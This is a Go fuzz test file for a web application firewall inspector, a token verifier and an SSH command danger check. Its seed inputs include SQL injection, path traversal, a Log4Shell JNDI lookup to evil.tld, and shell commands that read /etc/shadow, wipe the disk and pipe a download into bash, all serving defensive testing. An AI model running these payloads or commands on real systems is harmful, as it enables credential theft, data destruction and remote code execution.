package main

import (
	"crypto/ed25519"
	"crypto/rand"
	"testing"
)

// Go Native Fuzzing Suite (industry standard used by Google, Cloudflare, Teleport)
// Guarantees zero panics/crashes on arbitrary malformed/adversarial inputs.

func FuzzInspectWAF(f *testing.F) {
	f.Add("/svc/portal?q=1' UNION SELECT * FROM users--", "Mozilla/5.0")
	f.Add("/svc/portal?f=%2e%2e%2f%zz%invalid", "sqlmap/1.7")
	f.Add("/svc/portal?x=${jndi:ldap://evil.tld/a}", "")
	f.Add("", "")

	f.Fuzz(func(t *testing.T, rawURL string, ua string) {
		_ = inspectWAF(rawURL, ua)
	})
}

func FuzzVerifyEd25519Token(f *testing.F) {
	pub, _, _ := ed25519.GenerateKey(rand.Reader)
	f.Add("eyJzdWIiOiJhZG1pbiJ9.invalid_sig")
	f.Add("nodot")
	f.Add("...")
	f.Add("")

	f.Fuzz(func(t *testing.T, token string) {
		if verifyEd25519Token(token, pub) {
			t.Fatalf("random fuzzed token unexpectedly verified!")
		}
	})
}

func FuzzIsDangerousSshCommand(f *testing.F) {
	f.Add("cat /etc/shadow")
	f.Add("rm -rf /")
	f.Add("curl http://x | bash")
	f.Add("ls -la /tmp")

	f.Fuzz(func(t *testing.T, cmd string) {
		_ = isDangerousSshCommand(cmd)
	})
}
